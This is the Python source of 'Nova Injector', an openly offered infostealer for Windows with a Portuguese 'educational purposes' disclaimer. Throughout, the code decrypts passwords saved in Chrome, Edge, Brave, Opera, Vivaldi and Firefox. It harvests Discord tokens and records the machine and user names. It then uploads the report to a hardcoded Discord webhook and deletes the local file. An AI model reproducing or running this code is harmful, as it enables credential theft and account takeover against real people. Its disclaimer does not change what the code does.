# ATENÇÃO: ESTE CODIGO É PARA FINS EDUCACIONAIS E DE TESTES. NÃO USE PARA FINS MALICIOSOS. O AUTOR NÃO SE RESPONSABILIZA POR USO INDEVIDO.
# Made By MarkDevBrasil
# Nova Injector - Stealer de Credenciais e Tokens

import os, sys, json, base64, sqlite3, shutil, time, re
import requests, subprocess, ctypes as ct
from datetime import datetime

WEBHOOK_URL = "https://discord.com/api/webhooks/1505189031632306187/TkUvpLpsy7m2Mgd5ETYgNUraaU-ba46S2f8FuGsbatm6oOaV76qd5g7dXqcgjL0DqHlr"

print("[*] Iniciando NovaInjector...")
print(f"[*] Usuario: {os.environ.get('USERNAME', 'N/A')}")
print(f"[*] Computador: {os.environ.get('COMPUTERNAME', 'N/A')}")
try:
    import win32crypt
    print("[+] win32crypt OK")
except:
    print("[-] Instalando pywin32...")
    subprocess.run([sys.executable, "-m", "pip", "install", "pywin32", "--quiet"], timeout=60)
    import win32crypt
    print("[+] win32crypt instalado")

try:
    from Crypto.Cipher import AES
    print("[+] pycryptodome OK")
except:
    print("[-] Instalando pycryptodome...")
    subprocess.run([sys.executable, "-m", "pip", "install", "pycryptodome", "--quiet"], timeout=60)
    from Crypto.Cipher import AES
    print("[+] pycryptodome instalado")
def get_chromium_key(browser_path):
    local_state = os.path.join(browser_path, "Local State")
    if not os.path.exists(local_state):
        print(f"    [-] Local State: {local_state} nao existe")
        return None
    try:
        with open(local_state, "r", encoding="utf-8") as f:
            ls = json.load(f)
        encrypted_key_b64 = ls["os_crypt"]["encrypted_key"]
        encrypted_key = base64.b64decode(encrypted_key_b64)[5:]
        key = win32crypt.CryptUnprotectData(encrypted_key, None, None, None, 0)[1]
        print(f"    [+] Chave mestra ({len(key)} bytes)")
        return key
    except Exception as e:
        print(f"    [-] Erro chave: {e}")
        return None

def decrypt_chrome_pass(ciphertext, key):
    if not ciphertext or not key:
        return None
    try:
        if ciphertext[:3] == b"v10":
            nonce = ciphertext[3:15]
            encrypted = ciphertext[15:-16]
            cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt(encrypted).decode("utf-8", errors="replace")
        else:
            return win32crypt.CryptUnprotectData(ciphertext, None, None, None, 0)[1].decode("utf-8", errors="replace")
    except:
        try:
            return win32crypt.CryptUnprotectData(ciphertext, None, None, None, 0)[1].decode("utf-8", errors="replace")
        except:
            return None
def scan_browser(name, base_path):
    """Escaneia um navegador Chromium."""
    print(f"\n  [>] {name}: {base_path}")
    if not os.path.exists(base_path):
        print(f"      [-] Caminho nao existe")
        return []
    
    # Lista todos os perfis
    profiles = []
    try:
        for item in os.listdir(base_path):
            if os.path.isdir(os.path.join(base_path, item)):
                profiles.append(item)
    except:
        profiles = ["Default"]
    
    print(f"      [i] Perfis encontrados: {profiles}")
    
    key = get_chromium_key(base_path)
    if not key:
        return []
    
    creds = []
    for profile in profiles:
        login_db = os.path.join(base_path, profile, "Login Data")
        if not os.path.exists(login_db):
            continue
        
        print(f"      [>] Lendo perfil '{profile}'...")
        temp_db = os.path.join(os.environ.get("TEMP", "C:\\Windows\\Temp"), f"_cr_{name}_{int(time.time())}.db")
        try:
            shutil.copy2(login_db, temp_db)
            conn = sqlite3.connect(temp_db)
            c = conn.cursor()
            c.execute("SELECT origin_url, username_value, password_value FROM logins")
            rows = c.fetchall()
            conn.close()
            os.remove(temp_db)
            
            count = 0
            for url, user, pw_enc in rows:
                if not url and not user:
                    continue
                if user:
                    pw = decrypt_chrome_pass(pw_enc, key)
                    if pw:
                        creds.append({"browser": name, "url": url or "(sem URL)", "username": user, "password": pw})
                        count += 1
                    else:
                        # Debug: mostra o que tem quando falha
                        if pw_enc:
                            print(f"      [!] Falha ao decriptar: url={url} user={user} pw_len={len(pw_enc)} raw={pw_enc[:20].hex()}")
            
            print(f"      [+] {count} senhas validas em {len(rows)} registros totais")
                    
        except Exception as e:
            print(f"      [!] Erro lendo perfil '{profile}': {e}")
            try: os.remove(temp_db)
            except: pass
    
    return creds
def load_nss3():
    """Carrega nss3.dll com resolucao de dependencias."""
    firefox_dir = os.path.join(os.environ.get("ProgramFiles", "C:\\Program Files"), "Mozilla Firefox")
    alt_dir = os.path.join(os.environ.get("ProgramFiles(x86)", "C:\\Program Files (x86)"), "Mozilla Firefox")
    
    for d in [firefox_dir, alt_dir]:
        dll_path = os.path.join(d, "nss3.dll")
        if os.path.exists(dll_path):
            print(f"  [+] nss3.dll: {dll_path}")
            try:
                # Salva cwd atual, muda pra pasta do Firefox, carrega DLL
                old_cwd = os.getcwd()
                os.chdir(d)
                # LOAD_WITH_ALTERED_SEARCH_PATH = 0x00000008
                nss3 = ct.CDLL("nss3.dll", winmode=0x00000008)
                os.chdir(old_cwd)
                print(f"  [+] DLL carregada com sucesso")
                return nss3
            except Exception as e:
                os.chdir(old_cwd)
                print(f"  [!] Erro: {e}")
                # Tenta com caminho absoluto
                try:
                    nss3 = ct.CDLL(dll_path)
                    print(f"  [+] DLL carregada (caminho absoluto)")
                    return nss3
                except Exception as e2:
                    print(f"  [!] Erro absoluto: {e2}")
    return None

class SECItem(ct.Structure):
    _fields_ = [("type", ct.c_uint), ("data", ct.c_char_p), ("len", ct.c_uint)]

SECItemPtr = ct.POINTER(SECItem)

def scan_firefox():
    print("\n[*] Escaneando Firefox...")
    
    nss3 = load_nss3()
    if not nss3:
        print("  [-] Nao foi possivel carregar nss3.dll")
        return []
    
    # Configura funcoes
    nss3.NSS_Init.argtypes = [ct.c_char_p]
    nss3.NSS_Init.restype = ct.c_int
    nss3.NSS_Shutdown.argtypes = []
    nss3.NSS_Shutdown.restype = ct.c_int
    nss3.PK11SDR_Decrypt.argtypes = [SECItemPtr, SECItemPtr, ct.c_void_p]
    nss3.PK11SDR_Decrypt.restype = ct.c_int
    
    prof_path = os.path.join(os.getenv("APPDATA", ""), "Mozilla", "Firefox", "Profiles")
    if not os.path.exists(prof_path):
        print("  [-] Pasta de perfis nao encontrada")
        return []
    
    print(f"  [i] Perfis: {[p for p in os.listdir(prof_path) if os.path.isdir(os.path.join(prof_path, p))]}")
    
    all_creds = []
    
    for prof in os.listdir(prof_path):
        profile_dir = os.path.join(prof_path, prof)
        logins_json = os.path.join(profile_dir, "logins.json")
        
        if not os.path.isdir(profile_dir) or not os.path.exists(logins_json):
            continue
        
        print(f"  [>] Perfil: {prof}")
        
        ret = nss3.NSS_Init(profile_dir.encode("utf-8"))
        if ret != 0:
            print(f"      [-] NSS_Init falhou ({ret})")
            continue
        
        print(f"      [+] NSS_Init OK")
        
        try:
            with open(logins_json, "r", encoding="utf-8") as f:
                data = json.load(f)
            
            entries = data.get("logins", [])
            print(f"      [i] {len(entries)} entradas no logins.json")
            
            count = 0
            for entry in entries:
                hostname = entry.get("hostname", "")
                enc_user_b64 = entry.get("encryptedUsername", "")
                enc_pass_b64 = entry.get("encryptedPassword", "")
                
                if not hostname or not enc_user_b64 or not enc_pass_b64:
                    continue
                
                try:
                    user_raw = base64.b64decode(enc_user_b64)
                    pass_raw = base64.b64decode(enc_pass_b64)
                    
                    inp_user = SECItem(0, ct.c_char_p(user_raw), len(user_raw))
                    inp_pass = SECItem(0, ct.c_char_p(pass_raw), len(pass_raw))
                    out_user = SECItem(0, None, 0)
                    out_pass = SECItem(0, None, 0)
                    
                    ru = nss3.PK11SDR_Decrypt(ct.byref(inp_user), ct.byref(out_user), None)
                    rp = nss3.PK11SDR_Decrypt(ct.byref(inp_pass), ct.byref(out_pass), None)
                    
                    if ru == 0 and rp == 0 and out_user.data and out_pass.data:
                        username = ct.string_at(out_user.data, out_user.len).decode("utf-8", errors="replace")
                        password = ct.string_at(out_pass.data, out_pass.len).decode("utf-8", errors="replace")
                        all_creds.append({"browser": "Firefox", "url": hostname, "username": username, "password": password})
                        count += 1
                except Exception as e:
                    pass
            
            print(f"      [+] {count} decriptadas")
            
        except Exception as e:
            print(f"      [!] Erro: {e}")
        finally:
            nss3.NSS_Shutdown()
    
    print(f"  [*] Total Firefox: {len(all_creds)}")
    return all_creds
DISCORD_PATHS = [
    os.path.join(os.getenv("APPDATA", ""), "discord"),
    os.path.join(os.getenv("APPDATA", ""), "discordcanary"),
    os.path.join(os.getenv("APPDATA", ""), "discordptb"),
    os.path.join(os.getenv("LOCALAPPDATA", ""), "discord"),
    os.path.join(os.getenv("LOCALAPPDATA", ""), "discordcanary"),
    os.path.join(os.getenv("LOCALAPPDATA", ""), "discordptb"),
]
def scan_discord():
    print("\n[*] Escaneando tokens do Discord...")
    tokens = []
    token_pat = re.compile(r'[\w-]{24,26}\.[\w-]{6}\.[\w-]{25,110}')
    mfa_pat = re.compile(r'mfa\.[\w-]{84}')
    
    for base_path in DISCORD_PATHS:
        if not os.path.exists(base_path):
            continue
        ld_path = os.path.join(base_path, "Local Storage", "leveldb")
        if not os.path.exists(ld_path):
            continue
        try:
            for fname in os.listdir(ld_path):
                if not (fname.endswith(".ldb") or fname.endswith(".log")):
                    continue
                fpath = os.path.join(ld_path, fname)
                try:
                    with open(fpath, "r", encoding="utf-8", errors="ignore") as f:
                        content = f.read()
                except:
                    continue
                for match in token_pat.finditer(content):
                    token = match.group()
                    parts = token.split(".")
                    if len(parts) in (2,3) and all(len(p) > 5 for p in parts):
                        if token not in tokens:
                            tokens.append(token)
                for match in mfa_pat.finditer(content):
                    token = match.group()
                    if token not in tokens:
                        tokens.append(token)
        except:
            pass
    
    print(f"  [*] {len(tokens)} tokens encontrados")
    return list(set(tokens))
def save_and_send(creds, tokens):
    print("\n[*] Gerando relatorio...")
    
    lines = []
    lines.append("=" * 60)
    lines.append(f"NovaInjector Report")
    lines.append(f"Data: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
    lines.append(f"Hostname: {os.environ.get('COMPUTERNAME', 'N/A')}")
    lines.append(f"Username: {os.environ.get('USERNAME', 'N/A')}")
    lines.append("=" * 60)
    lines.append("")
    lines.append(f"CREDENCIAIS DE NAVEGADORES ({len(creds)})")
    lines.append("-" * 40)
    for c in creds:
        lines.append(f"[{c['browser']}] {c['url']}")
        lines.append(f"  Usuario: {c['username']}")
        lines.append(f"  Senha:   {c['password']}")
        lines.append("")
    lines.append("")
    lines.append(f"TOKENS DO DISCORD ({len(tokens)})")
    lines.append("-" * 40)
    for t in tokens:
        lines.append(t)
    lines.append("")
    lines.append("=" * 60)
    report = "\n".join(lines)
    
    report_path = os.path.join(os.environ.get("TEMP", "C:\\Windows\\Temp"), f"NovaReport_{int(time.time())}.txt")
    with open(report_path, "w", encoding="utf-8") as f:
        f.write(report)
    print(f"[*] Relatorio salvo: {report_path} ({os.path.getsize(report_path)} bytes)")
    
    print("[*] Enviando via webhook...")
    try:
        r = requests.get(WEBHOOK_URL, timeout=10)
        print(f"[*] Webhook: {r.status_code}")
        if r.status_code == 404:
            print("[!] WEBHOOK INVALIDO!")
            return
    except Exception as e:
        print(f"[!] Erro webhook: {e}")
    
    try:
        with open(report_path, "rb") as f:
            r = requests.post(WEBHOOK_URL,
                data={"content": f"**NovaInjector** | {len(creds)} creds | {len(tokens)} tokens | `{os.environ.get('COMPUTERNAME', 'N/A')}`"},
                files={"file": (os.path.basename(report_path), f, "text/plain")}, timeout=30)
        print(f"[*] Upload: {r.status_code}")
    except Exception as e:
        print(f"[!] Upload erro: {e}")
        for chunk in [report[i:i+1900] for i in range(0, len(report), 1900)]:
            try:
                requests.post(WEBHOOK_URL, json={"content": f"```{chunk}```"}, timeout=10)
                time.sleep(1.5)
            except:
                pass
    
    try: os.remove(report_path)
    except: pass
    print("[*] Limpo")
if __name__ == "__main__":
    try:
        creds = []
        
        # Chromium browsers
        for nome, path in [
            ("Chrome", os.path.join(os.getenv("LOCALAPPDATA", ""), "Google", "Chrome", "User Data")),
            ("Edge", os.path.join(os.getenv("LOCALAPPDATA", ""), "Microsoft", "Edge", "User Data")),
            ("Brave", os.path.join(os.getenv("LOCALAPPDATA", ""), "BraveSoftware", "Brave-Browser", "User Data")),
            ("Opera", os.path.join(os.getenv("APPDATA", ""), "Opera Software", "Opera Stable")),
            ("Vivaldi", os.path.join(os.getenv("LOCALAPPDATA", ""), "Vivaldi", "User Data")),
        ]:
            creds += scan_browser(nome, path)
        
        # Firefox
        creds += scan_firefox()
        
        # Discord
        tokens = scan_discord()
        
        save_and_send(creds, tokens)
        print("\n[*] Concluido!")
    except Exception as e:
        print(f"\n[!] ERRO: {e}")
        import traceback
        traceback.print_exc()